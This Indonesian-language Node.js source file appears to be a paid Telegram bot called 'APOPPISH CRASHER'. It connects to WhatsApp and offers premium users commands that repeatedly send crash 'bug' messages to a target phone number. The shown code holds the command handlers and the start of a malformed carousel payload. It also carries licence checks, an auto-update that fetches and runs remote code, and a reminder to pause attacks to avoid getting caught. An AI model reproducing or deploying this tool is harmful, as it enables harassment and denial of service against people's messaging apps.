const { Telegraf, Markup, session } = require("telegraf");
const fs = require('fs');
const moment = require('moment-timezone');
const {
    makeWASocket,
    fetchLatestBaileysVersion,
    useMultiFileAuthState,
    DisconnectReason,
    generateWAMessageFromContent,
    prepareWAMessageMedia,
    generateWAMessage,
} = require("@whiskeysockets/baileys");
const pino = require('pino');
const path = require("path");
const chalk = require('chalk');
const { TOKEN_USER, ModuleApiBot } = require("./config.js");
const crypto = require('crypto');
const axios = require("axios");

// ==================== SHIM makeInMemoryStore ====================
const makeInMemoryStore = (config) => ({
    bind: (ev) => console.log(chalk.yellow("[SHIM] Store bound")),
    readFromFile: () => {},
    writeToFile: () => {}
});
// ===============================================================

const G1 = './Invisible.jpg';
const premiumFile = './Database/premiumuser.json';
const ownerFile = './Database/owneruser.json';
const adminFile = './Database/adminuser.json';
const TOKENS_FILE = "./tokens.json";

// ==================== KONFIGURASI ANTI-COLONG ====================
const GITHUB_TOKEN_LIST_URL = "https://raw.githubusercontent.com/tahmilputra0-jpg/toke/refs/heads/main/Token.json";
const RAW_UPDATE_URL = "https://raw.githubusercontent.com/tahmilputra0-jpg/toke/refs/heads/main/v10.js";
const SCRIPT_FILE_NAME = __filename;
const UPDATE_TMP = "./.update_tmp.js";
const VERSION_FILE = "./.version_cache.json";
const BUILD_SIGNATURE = "TAKASHI-V10-SECURE-2025";

// ==================== EXPIRED SYSTEM ====================
const EXPIRED_AT = moment.tz("2027-12-31 23:59:59", "Asia/Jakarta");

let isExpired = false;

let bots = [];
const bot = new Telegraf(TOKEN_USER);
bot.use(session());

// ==================== ANTI-TAMPER ====================
const _origExit = process.exit.bind(process);
process.exit = (code) => {
    console.log(chalk.red.bold(`\n[SECURITY] Proses dihentikan (code ${code}). Hubungi owner untuk akses.`));
    return _origExit(code);
};

// ==================== VALIDASI TOKEN (STRICT - ARRAY) ====================
async function fetchValidTokens() {
    if (!GITHUB_TOKEN_LIST_URL || GITHUB_TOKEN_LIST_URL.trim() === "") {
        console.log(chalk.red.bold("❌ GITHUB_TOKEN_LIST_URL tidak diisi! Bot tidak boleh jalan."));
        process.exit(1);
    }

    try {
        const response = await axios.get(GITHUB_TOKEN_LIST_URL, {
            timeout: 15000,
            headers: { 'Cache-Control': 'no-cache' }
        });

        const data = response.data;

        if (!Array.isArray(data)) {
            console.log(chalk.red.bold("❌ Format Token.json salah. Harus array: [\"token1\",\"token2\"]"));
            process.exit(1);
        }

        const tokens = data.map(t => String(t).trim()).filter(Boolean);

        if (!tokens.length) {
            console.log(chalk.red.bold("❌ Token.json kosong. Tambahkan token dulu di GitHub."));
            process.exit(1);
        }

        return tokens;
    } catch (error) {
        console.log(chalk.red.bold("❌ Gagal fetch Token.json: " + error.message));
        console.log(chalk.yellow("Bot berhenti karena tidak bisa verifikasi token."));
        process.exit(1);
    }
}

async function validateToken() {
    console.log(chalk.blue("🔍 Memeriksa token..."));
    const validTokens = await fetchValidTokens();

    if (!validTokens.includes(String(TOKEN_USER).trim())) {
        console.log(chalk.red.bold("🚫 TOKEN TIDAK TERDAFTAR. Hubungi owner untuk membeli akses."));
        process.exit(1);
    }

    console.log(chalk.green("✅ TOKEN TERVERIFIKASI"));
    checkExpired();
}

// ==================== CEK EXPIRED ====================
function checkExpired() {
    const now = moment().tz("Asia/Jakarta");
    if (now.isAfter(EXPIRED_AT)) {
        isExpired = true;
        console.log(chalk.red.bold("╔══════════════════════════════════════╗"));
        console.log(chalk.red.bold("║        ⚠️  SCRIPT EXPIRED  ⚠️        ║"));
        console.log(chalk.red.bold("╚══════════════════════════════════════╝"));
        console.log(chalk.white(`\nScript expired pada: ${chalk.yellow(EXPIRED_AT.format("DD-MM-YYYY HH:mm"))}`));
        console.log(chalk.white("Bot tetap jalan, tapi hanya bisa update.\n"));
    } else {
        const sisaHari = EXPIRED_AT.diff(now, 'days');
        console.log(chalk.yellow(`📅 Expired: ${EXPIRED_AT.format("DD-MM-YYYY HH:mm")} (${sisaHari} hari lagi)`));
    }
    startBot();
}

// ==================== ANIMASI UPDATE ====================
function animateUpdate(step, total, label) {
    const width = 25;
    const filled = Math.round((step / total) * width);
    const bar = "█".repeat(filled) + "░".repeat(width - filled);
    const percent = Math.round((step / total) * 100);
    const spinner = ["⠋","⠙","⠹","⠸","⠼","⠴","⠦","⠧","⠇","⠏"][step % 10];
    process.stdout.write(`\r${chalk.cyan(spinner)} ${chalk.white(label)} ${chalk.green(bar)} ${chalk.yellow(percent + "%")}   `);
    if (step >= total) process.stdout.write("\n");
}

const sleep = (ms) => new Promise(r => setTimeout(r, ms));

// ==================== AUTO UPDATE ====================
async function autoUpdateScript(force = false) {
    console.log(chalk.cyan.bold("\n╔══════════════════════════════════════╗"));
    console.log(chalk.cyan.bold("║        🔄 AUTO UPDATE SCRIPT         ║"));
    console.log(chalk.cyan.bold("╚══════════════════════════════════════╝\n"));

    try {
        animateUpdate(1, 5, "📦 Backup file lama...");
        if (fs.existsSync(SCRIPT_FILE_NAME)) {
            fs.copyFileSync(SCRIPT_FILE_NAME, SCRIPT_FILE_NAME + ".bak");
        }
        await sleep(400);

        animateUpdate(2, 5, "📥 Download file baru...");
        const response = await axios.get(RAW_UPDATE_URL, {
            timeout: 30000,
            responseType: 'text',
            headers: { 'Cache-Control': 'no-cache' }
        });
        await sleep(400);

        animateUpdate(3, 5, "🔍 Verifikasi file...");
        const newContent = response.data;
        if (!newContent || newContent.length < 1000) {
            throw new Error("File baru tidak valid / terlalu kecil.");
        }
        if (!newContent.includes("Telegraf") && !newContent.includes("require(")) {
            throw new Error("File baru bukan script bot yang valid.");
        }
        await sleep(400);

        animateUpdate(4, 5, "💾 Menulis file baru...");
        fs.writeFileSync(UPDATE_TMP, newContent, 'utf8');
        await sleep(400);

        animateUpdate(5, 5, "🔄 Menyimpan perubahan...");
        if (fs.existsSync(SCRIPT_FILE_NAME)) {
            fs.unlinkSync(SCRIPT_FILE_NAME);
        }
        fs.renameSync(UPDATE_TMP, SCRIPT_FILE_NAME);

        if (fs.existsSync(VERSION_FILE)) {
            fs.unlinkSync(VERSION_FILE);
        }

        await sleep(300);
        console.log(chalk.green.bold("\n✅ Update berhasil! File lama dihapus & diganti baru.\n"));
        return true;

    } catch (err) {
        console.log(chalk.red.bold(`\n❌ Update gagal: ${err.message}\n`));
        if (fs.existsSync(SCRIPT_FILE_NAME + ".bak")) {
            try {
                fs.copyFileSync(SCRIPT_FILE_NAME + ".bak", SCRIPT_FILE_NAME);
                console.log(chalk.yellow("♻️ File lama di-restore dari backup."));
            } catch (e) {}
        }
        return false;
    }
}

// ==================== HANDLER TOMBOL UPDATE ====================
bot.action('do_update', async (ctx) => {
    await ctx.answerCbQuery("🚀 Memulai update...");
    const msg = await ctx.reply("🔄 <b>Memulai proses update...</b>\n\n<b>Progress:</b>", { parse_mode: 'HTML' });

    const steps = [
        "📦 Backup file lama...",
        "📥 Download file baru dari GitHub...",
        "🔍 Verifikasi integrity...",
        "💾 Menulis file baru...",
        "🔄 Menyimpan perubahan..."
    ];

    for (let i = 0; i < steps.length; i++) {
        const width = 20;
        const filled = Math.round(((i + 1) / steps.length) * width);
        const bar = "█".repeat(filled) + "░".repeat(width - filled);
        const percent = Math.round(((i + 1) / steps.length) * 100);
        const spinner = ["⠋","⠙","⠹","⠸","⠼"][i];
        await ctx.telegram.editMessageText(
            ctx.chat.id, msg.message_id, undefined,
            `🔄 <b>Proses Update</b>\n\n${spinner} ${steps[i]}\n\n<code>${bar}</code> ${percent}%`,
            { parse_mode: 'HTML' }
        ).catch(() => {});
        await sleep(800);
    }

    const success = await autoUpdateScript(true);

    if (success) {
        await ctx.telegram.editMessageText(
            ctx.chat.id, msg.message_id, undefined,
            `✅ <b>Update Berhasil!</b>\n\n📄 File lama dihapus\n📥 File baru dari GitHub terpasang\n\n🔄 Bot akan restart otomatis dalam 3 detik...`,
            { parse_mode: 'HTML' }
        ).catch(() => {});

        setTimeout(() => {
            const { spawn } = require('child_process');
            spawn(process.execPath, [SCRIPT_FILE_NAME], { stdio: 'inherit', detached: true }).unref();
            process.exit(0);
        }, 3000);
    } else {
        await ctx.telegram.editMessageText(
            ctx.chat.id, msg.message_id, undefined,
            `❌ <b>Update Gagal</b>\n\nHubungi developer: @hayukaStore`,
            { parse_mode: 'HTML' }
        ).catch(() => {});
    }
});

// ==================== MIDDLEWARE BLOKIR EXPIRED ====================
bot.use(async (ctx, next) => {
    if (!isExpired) return next();

    if (ctx.callbackQuery?.data === 'do_update') return next();

    const now = moment().tz("Asia/Jakarta");
    const caption = `⚠️ <b>SCRIPT SUDAH KADALUARSA</b>\n\n` +
        `📅 Expired: <code>${EXPIRED_AT.format("DD-MM-YYYY HH:mm")}</code>\n` +
        `📆 Sekarang: <code>${now.format("DD-MM-YYYY HH:mm")}</code>\n\n` +
        `Silakan update ke versi terbaru untuk melanjutkan penggunaan bot.\n` +
        `Klik tombol di bawah untuk update otomatis.`;

    const keyboard = Markup.inlineKeyboard([
        [Markup.button.callback('🔄 Update Sekarang', 'do_update')],
        [Markup.button.url('👨‍💻 Hubungi Developer', 'https://t.me/hayukaStore')]
    ]);

    try {
        if (ctx.callbackQuery) {
            await ctx.answerCbQuery("⚠️ Script expired! Silakan update dulu.", { show_alert: true });
            await ctx.reply(caption, { parse_mode: 'HTML', ...keyboard });
        } else {
            await ctx.reply(caption, { parse_mode: 'HTML', ...keyboard });
        }
    } catch (e) {
        console.log(chalk.yellow(`Gagal kirim pesan expired: ${e.message}`));
    }
});

// ==================== START BOT ====================
function startBot() {
    console.clear();
    console.log(chalk.bold.white("APOPPISH CRASHER"));
    console.log(chalk.bold.white("DEVELOPER:") + chalk.bold.blue("@hayukaStore"));
    console.log(chalk.bold.white("VERSION:") + chalk.bold.blue("10.0.0"));
    console.log(chalk.bold.white("SIGNATURE:") + chalk.bold.gray(BUILD_SIGNATURE));
    console.log(chalk.bold.white("EXPIRED:") + chalk.bold.yellow(EXPIRED_AT.format("DD-MM-YYYY HH:mm")));

    if (isExpired) {
        console.log(chalk.red.bold("⚠️  STATUS: EXPIRED - Hanya bisa update!\n"));
    } else {
        console.log(chalk.bold.green("Bot Berjalan. . .\n"));
    }
}

validateToken();

// ==================== GITHUB ACCESS (Optional) ====================
let githubToken = process.env.GH_TOKEN || "";
let owner = "tahmilputra0-jpg";
let repo = "toke";

async function loadOctokit() {
    const { Octokit } = await import('@octokit/rest');
    return new Octokit({ auth: githubToken });
}

async function getGitHubData(path) {
    const octokit = await loadOctokit();
    try {
        const response = await octokit.repos.getContent({ owner, repo, path });
        const content = Buffer.from(response.data.content, 'base64').toString();
        return { data: JSON.parse(content), sha: response.data.sha };
    } catch (error) {
        console.error("Error fetching:", error);
        return { data: null, sha: null };
    }
}

async function updateGitHubData(path, content, sha) {
    const octokit = await loadOctokit();
    try {
        await octokit.repos.createOrUpdateFileContents({
            owner, repo, path, message: `Update`,
            content: Buffer.from(JSON.stringify(content, null, 2)).toString('base64'), sha,
        });
        console.log(`updated successfully.`);
    } catch (error) {
        console.error("Error updating data on GitHub:", error);
    }
}

// ==================== GLOBAL VARS ====================
let Sat = null;
let isWhatsAppConnected = false;
let linkedWhatsAppNumber = '';
const usePairingCode = true;

const randomImages = [ "https://files.catbox.moe/zfwj07.jpg" ];
const getRandomImage = () => randomImages[Math.floor(Math.random() * randomImages.length)];

function getPushName(ctx) { return ctx.from.first_name || "Pengguna"; }

const getUptime = () => {
    const uptimeSeconds = process.uptime();
    const hours = Math.floor(uptimeSeconds / 3600);
    const minutes = Math.floor((uptimeSeconds % 3600) / 60);
    const seconds = Math.floor(uptimeSeconds % 60);
    return `${hours}h ${minutes}m ${seconds}s`;
};

const question = (query) => new Promise((resolve) => {
    const rl = require('readline').createInterface({ input: process.stdin, output: process.stdout });
    rl.question(query, (answer) => { rl.close(); resolve(answer); });
});

const store = makeInMemoryStore({ logger: pino().child({ level: 'silent', stream: 'store' }) });

const startSesi = async () => {
    const { state, saveCreds } = await useMultiFileAuthState('./session');
    const { version } = await fetchLatestBaileysVersion();

    const connectionOptions = {
        version, keepAliveIntervalMs: 30000, printQRInTerminal: false,
        logger: pino({ level: "silent" }), auth: state, browser: ['Mac OS', 'Safari', '10.15.7'],
        getMessage: async (key) => ({ conversation: 'P' }),
    };

    Sat = makeWASocket(connectionOptions);
    Sat.ev.on('creds.update', saveCreds);
    store.bind(Sat.ev);

    Sat.ev.on('connection.update', (update) => {
        const { connection, lastDisconnect } = update;
        if (connection === 'open') {
            isWhatsAppConnected = true;
            console.log(chalk.white.bold(`\n╭━━━━━━━━━━━━━━━━━━━━━━❍\n┃  ${chalk.green.bold('WHATSAPP CONNECTED')}\n╰━━━━━━━━━━━━━━━━━━━━━━❍`));
        }
        if (connection === 'close') {
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log(chalk.white.bold(`\n╭━━━━━━━━━━━━━━━━━━━━━━❍\n┃ ${chalk.red.bold('WHATSAPP DISCONNECTED')}\n╰━━━━━━━━━━━━━━━━━━━━━━❍`),
                shouldReconnect ? chalk.white.bold(`\n╭━━━━━━━━━━━━━━━━━━━━━━❍\n┃ ${chalk.red.bold('RECONNECTING AGAIN')}\n╰━━━━━━━━━━━━━━━━━━━━━━❍`) : ''
            );
            if (shouldReconnect) startSesi();
            isWhatsAppConnected = false;
        }
    });
}

const loadJSON = (file) => {
    if (!fs.existsSync(file)) return [];
    try { return JSON.parse(fs.readFileSync(file, 'utf8')); } catch { return []; }
};
const saveJSON = (file, data) => { fs.writeFileSync(file, JSON.stringify(data, null, 2)); };

let ownerUsers = loadJSON(ownerFile);
let adminUsers = loadJSON(adminFile);
let premiumUsers = loadJSON(premiumFile);

// Middleware
const checkOwner = (ctx, next) => {
    if (!ownerUsers.includes(ctx.from.id.toString())) return ctx.reply("❌ Command ini Khusus Pemilik Bot");
    next();
};
const checkAdmin = (ctx, next) => {
    if (!adminUsers.includes(ctx.from.id.toString())) return ctx.reply("❌ Anda bukan Admin.");
    next();
};
const checkPremium = (ctx, next) => {
    if (!premiumUsers.includes(ctx.from.id.toString())) return ctx.reply("❌ Anda bukan pengguna premium.");
    next();
};
const checkWhatsAppConnection = (ctx, next) => {
  if (!isWhatsAppConnected) { ctx.reply(`\n❌ Nomor sender tidak di temukan atau tidak terhubung\n`); return; }
  next();
};

async function editMenu(ctx, caption, buttons) {
  try {
    await ctx.editMessageMedia(
      { type: 'photo', media: getRandomImage(), caption, parse_mode: 'Markdown' },
      { reply_markup: buttons.reply_markup }
    );
  } catch (error) {
    console.error('Error editing menu:', error);
    await ctx.reply('Maaf, terjadi kesalahan saat mengedit pesan.');
  }
}

// ==================== MENU ====================
bot.command('start', async (ctx) => {
    const RandomBgtJir = getRandomImage();
    const waktuRunPanel = getUptime();
    const senderId = ctx.from.id;

    await ctx.replyWithPhoto(RandomBgtJir, {
        caption: `\`\`\`
╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )
┃◇ Name : hayuka
┃◇ Version : 10.0
┃◇ Developer : @hayukaStore
┃◇ User ID : ${senderId}
┃◇ Online : ${waktuRunPanel}
┃◇ Expired : ${EXPIRED_AT.format("DD-MM-YYYY")}
╰━━━━━━━━━━━━━━━━━━⭓
Select Button Below Here.\`\`\``,
         parse_mode: 'Markdown',
         ...Markup.inlineKeyboard([
         [ Markup.button.callback('BUG OPTION', 'indictive1'), Markup.button.callback('OWNER MENU', 'indictive2') ],
         [ Markup.button.url('⌜ Developer ⌟', 'https://t.me/Gabrieltzyproooool') ],
         [ Markup.button.callback('CEK ID', 'cekid'), Markup.button.callback('THANKS', 'Thanks') ]
       ])
    });
});

bot.action('cekid', async (ctx) => {
    const buttons = Markup.inlineKeyboard([[Markup.button.callback('⌫ Back to Menu', 'startback')]]);
    const caption = `\`\`\`𝗜𝗗 𝗧𝗘𝗟𝗘𝗚𝗥𝗔𝗠 𝗔𝗡𝗗𝗔\n\n𝗨𝘀𝗲𝗿𝗻𝗮𝗺𝗲 : ${ctx.from.first_name}\n𝗜𝗗 : ${ctx.from.id}\`\`\``;
    await editMenu(ctx, caption, buttons);
});

bot.action('indictive1', async (ctx) => {
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('⌫ Back to Menu', 'startback')],
    [Markup.button.url('🍷', 'https://t.me/Gabrieltzyproooool')],
  ]);
  const caption = `\`\`\`╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )\n┃◇ Name : hayuka\n┃◇ Version : 10.0\n┃◇ Developer : @hayukaStore\n┃◇ User ID : ${ctx.from.id}\n┃◇ Online : ${getUptime()}\n┃◇ Expired : ${EXPIRED_AT.format("DD-MM-YYYY")}\n╰━━━━━━━━━━━━━━━━━━⭓\n╭━( 𝙰𝙿𝙾𝙿𝙿𝙸𝚂𝙷 𝙱𝚄𝙶)\n┃◇ /ghostfc[ 62xxx ]\n┃◇ /xcbeta [ 62xxx ]\n┃◇ /fcios [ 62xxx ]\n┃◇ /crastks [ 62xxx ]\n┃◇ /xcdelay [ 62xxx ]\n╰━━━━━━━━━━━━━━━━━━⭓\`\`\``;
  await editMenu(ctx, caption, buttons);
});

bot.action('indictive2', async (ctx) => {
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('⌫ Back to Menu', 'startback')],
    [Markup.button.url('🍷', 'https://t.me/@hayukaStore')],
  ]);
  const caption = `\`\`\`╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )\n┃◇ Name : hayuka\n┃◇ Version : 10.0\n┃◇ Developer : @hayukaStore\n┃◇ User ID : ${ctx.from.id}\n┃◇ Online : ${getUptime()}\n┃◇ Expired : ${EXPIRED_AT.format("DD-MM-YYYY")}\n╰━━━━━━━━━━━━━━━━━━⭓\n╭━( 𝙾𝚆𝙽𝙴𝚁 𝙼𝙴𝙽𝚄 )\n┃◇ /addprem [ id ]\n┃◇ /delprem [ id ]\n┃◇ /cekprem \n┃◇ /pairing [ 62xxx ]\n┃◇ /addadmin [ id ]\n┃◇ /deladmin [ id ]\n╰━━━━━━━━━━━━━━━━━━⭓\`\`\``;
  await editMenu(ctx, caption, buttons);
});

bot.action('Thanks', async (ctx) => {
  const buttons = Markup.inlineKeyboard([
    [Markup.button.callback('⌫ Back ', 'startback')],
    [Markup.button.url('Developer', 'https://t.me/TakashiMieAyam1')],
  ]);
  const caption = `\`\`\`╭━( 𝚃𝙷𝙰𝙽𝙺𝚂 𝚃𝙾 )\n┃◇ Wolf - Dixey\n┃◇ Gabriel - Dixey\n┃◇ ALL Oktagram Silent \n╰━━━━━━━━━━━━⭓\`\`\``;
  await editMenu(ctx, caption, buttons);
});

bot.action('startback', async (ctx) => {
  const buttons = Markup.inlineKeyboard([
         [ Markup.button.callback('BUG OPTION', 'indictive1'), Markup.button.callback('OWNER MENU', 'indictive2') ],
         [ Markup.button.url('⌜ DEVELOPER ⌟', 'https://t.me/TakashiMieAyam1') ],
         [ Markup.button.callback('CEK ID', 'cekid'), Markup.button.callback('THANKS TO', 'Thanks') ]
  ]);
  const caption = `\`\`\`╭━( 𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽 )\n┃◇ Name : hayuka\n┃◇ Version : 10.0\n┃◇ Developer : @hayukaStore\n┃◇ User ID : ${ctx.from.id}\n┃◇ Online : ${getUptime()}\n┃◇ Expired : ${EXPIRED_AT.format("DD-MM-YYYY")}\n╰━━━━━━━━━━━━━━━━━━⭓\nSelect Button Below Here.\`\`\` `;
  await editMenu(ctx, caption, buttons);
});

const donerespone = (target, ctx) => {
    const RandomBgtJir = getRandomImage();
    ctx.replyWithPhoto(RandomBgtJir, {
    caption: `\`\`\`\n#- T A K A S H I - M I T S U Y A \n└⊱ Please Pause During Bug So You Don't Get Caught\n──────────────────────\nTARGET ; ${target}\nSTATUS ; 🟢 Succesfully\n\n© Takasi Mitsuya\n\`\`\``,
         parse_mode: 'Markdown',
         ...Markup.inlineKeyboard([
           [ Markup.button.callback('⌫ Back to Menu', 'indictive1'), Markup.button.url('⌜ Dev ⌟', 'https://t.me/TakashiMieAyam1') ]
         ])
    });
    console.clear();
    console.log(chalk.black(chalk.bgGreen('Succes Send Bug By Takashi')));
}

// ==================== COMMAND BUG ====================
bot.command("ghostforce", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) { await VampireFCAllDev(target); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("xcbeta", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) { await VampireFCAllDev(target); await VampCrashBeta(target); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("fcios", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) {
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target); await Blank(target);
     await VampCrashFCIphone(target);
    }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("xcdelay", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 5; i++) { await RyuciDelay(target, false); await VampBroadcast(target, false); await protocolbug7(target, false); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

bot.command("crashapps", checkWhatsAppConnection, checkPremium, async (ctx) => {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply(`Example:\n\n/cmd 628xxxx`);
    let target = q.replace(/[^0-9]/g, '') + "@s.whatsapp.net";
    let ProsesAii = await ctx.reply(`🔄 Proses meluncurkan serangan...`);
    for (let i = 0; i < 15; i++) { await VampireFCAllDev(target); await VampireUi(target, false); await VampUrlCrash(target, false); }
    await ctx.telegram.editMessageText(ctx.chat.id, ProsesAii.message_id, undefined, `PROSES SEND BUG....\nTARGET : ${q}`);
    await donerespone(target, ctx);
});

// ==================== COMMAND ADMIN ====================
bot.command('addprem', checkAdmin, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /addprem 123456789");
    if (premiumUsers.includes(args[1])) return ctx.reply(`✅ Pengguna ${args[1]} sudah premium.`);
    premiumUsers.push(args[1]); saveJSON(premiumFile, premiumUsers);
    return ctx.reply(`🥳 Pengguna ${args[1]} sekarang premium!`);
});

bot.command('addadmin', checkOwner, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /addadmin 123456789");
    if (adminUsers.includes(args[1])) return ctx.reply(`✅ Pengguna ${args[1]} sudah Admin.`);
    adminUsers.push(args[1]); saveJSON(adminFile, adminUsers);
    return ctx.reply(`🎉 Pengguna ${args[1]} sekarang Admin!`);
});

bot.command('delprem', checkAdmin, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /delprem 123456789");
    if (!premiumUsers.includes(args[1])) return ctx.reply(`❌ Pengguna ${args[1]} tidak ada.`);
    premiumUsers = premiumUsers.filter(id => id !== args[1]); saveJSON(premiumFile, premiumUsers);
    return ctx.reply(`🚫 Pengguna ${args[1]} dihapus dari premium.`);
});

bot.command('deladmin', checkOwner, (ctx) => {
    const args = ctx.message.text.split(' ');
    if (args.length < 2) return ctx.reply("❌ Masukkan ID pengguna.\nContoh: /deladmin 123456789");
    if (!adminUsers.includes(args[1])) return ctx.reply(`❌ Pengguna ${args[1]} tidak ada.`);
    adminUsers = adminUsers.filter(id => id !== args[1]); saveJSON(adminFile, adminUsers);
    return ctx.reply(`🚫 Pengguna ${args[1]} dihapus dari Admin.`);
});

bot.command('cekprem', (ctx) => {
    if (premiumUsers.includes(ctx.from.id.toString())) return ctx.reply(`✅ Anda adalah pengguna premium.`);
    else return ctx.reply(`❌ Anda bukan pengguna premium.`);
});

bot.command("pairing", checkPremium, async (ctx) => {
    const args = ctx.message.text.split(" ");
    if (args.length < 2) return await ctx.reply("❌ Gunakan: /pairing <nomor_wa>");
    let phoneNumber = args[1].replace(/[^0-9]/g, '');
    if (Sat && Sat.user) return await ctx.reply("WhatsApp sudah terhubung.");
    try {
        const code = await Sat.requestPairingCode(phoneNumber, "APOPPISH");
        const formattedCode = code?.match(/.{1,4}/g)?.join("-") || code;
        await ctx.replyWithMarkdown(`\`\`\`Pairing!\nKode : ${formattedCode}\nNumber : ${phoneNumber}\`\`\``);
    } catch (error) { await ctx.reply("❌ Gagal pairing. Pastikan nomor valid."); }
});

// ==================== FUNGSI BUG ====================
const VampTagFc = {
  key: { fromMe: true, participant: "0@s.whatsapp.net", remoteJid: "status@broadcast" },
  message: {
    interactiveMessage: {
      body: { title: "Apoppish Is Back👻", text: "Apoppish Is Here", footer: "This Is wolf?", description: "?" },
      carouselMessage: { cards: [{
            header: {
              title: "Apoppish Is Back 😘",
              imageMessage: { url: "https://mmg.whatsapp.net/o1/v/t24/f2/m239/AQPEQi110T9Gr0bTYAdoYmRYfq_NuzRcLZ5AgBr1gyvXvLY6IU-SFSRGuWBUkGfgb6yFiVbiBGcUpp8dYWL18HriBIKNJQfpwS711PZz2g?ccb=9-4&oh=01_Q5Aa1gHPavy_w2xebEXpI3FdYVuKkB6Kl5QTrdMzgN79eHBdDw&oe=686CC8A3&_nc_sid=e6ed6c&mms3=true", mimetype: "image/jpeg", fileSha256: "VNzgOnwtFRZwLwsqGoNgStzUu6VsFq2E50ErDY3fxwU=", fileLength: "287554", height: 1024, width: 1024, mediaKey: "f8D56tNF7Jgdrde2qMbOBEXlKCH8hs1jckACfxMBUJ8=", fileEncSha256: "yrXtNzm9ItleMY2Yz3/kY9B660QmxAgg9xz9igALXeA=", directPath: "/o1/v/t24/f2/m239/AQPEQi110T9Gr0bTYAdoYmRYfq_NuzRcLZ5AgBr1gyvXvLY6IU-SFSRGuWBUkGfgb6yFiVbiBGcUpp8dYWL18HriBIKNJQfpwS711PZz2g?ccb=9-4&oh=01_Q5Aa1gHPavy_w2xebEXpI3FdYVuKkB6Kl5QTrdMzgN79eHBdDw&oe=686CC8A3&_nc_sid=e6ed6c", mediaKeyTimestamp: "1749372273", jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEAAQAMBIgACEQEDEQH/xAAwAAACAwEBAAAAAAAAAAAAAAAEBQACAwEGAQEBAQEBAAAAAAAAAAAAAAAAAQIDBP/aAAwDAQACEAMQAAAATcIlmMPMVJZoEBXJxSSaZ9JQNx7xKsGWD6V7O9yMm2vKBxhhKNfbYWiuFdEG+f6jqii00/xSwaLa0uf/xAAkEAACAgIBBAMBAQEAAAAAAAABAgARAxIhBBMxQRQiUWEFI//aAAgBAQABPwDthk4H2ETCXNQ9M49QYGF2PHqHA1KR7nx+J22LUI4CVQmOsZBPv1HznbVABMOI5Gq6oWTOhy9OwyI9bAx+31HUsmI0K4jo+IMwbkHmJnBNkC/2ZEJNg2IfqAS1kxlHDL6mDqcaK14zbRdSHI83MGdcWcOJ1GYZGbRSNvM4Rf7FLA2OQRyIWUxAAT9qoQ/9uSSD7EX6sQTxETYk3Qi5Fx/QWQfJjIATRupfBqAKhYGjxO1kKowAAq7h6XKVxv4LNREb/MyryzeWqfBbERzdgz4rhbA4NWZmHZbVh4jcgkCIi5mCAUb4j4m7eNVyAqj0RO7lff7A6PSzqM3ZSzlDMreIuHIcneGUl9NgpgXIVVTk50vWdRjw5MRzb2fFy9QV9CdBaHuGrA4nyAzorMuwszG6YioZhsz2Z1LJ2MoOuxNiJnIx4xsoGlNFzDJkxMrD6WJhcM3UYbGp5EzFtj+QOaozYfhm4/DAykzcf2bj8MDhfAMZy0//xAAZEQABBQAAAAAAAAAAAAAAAAAhARARIDD/2gAIAQIBAT8AoZcpj//EAB4RAAMAAQQDAAAAAAAAAAAAAAABEQIQITFREkFh/9oACAEDAQE/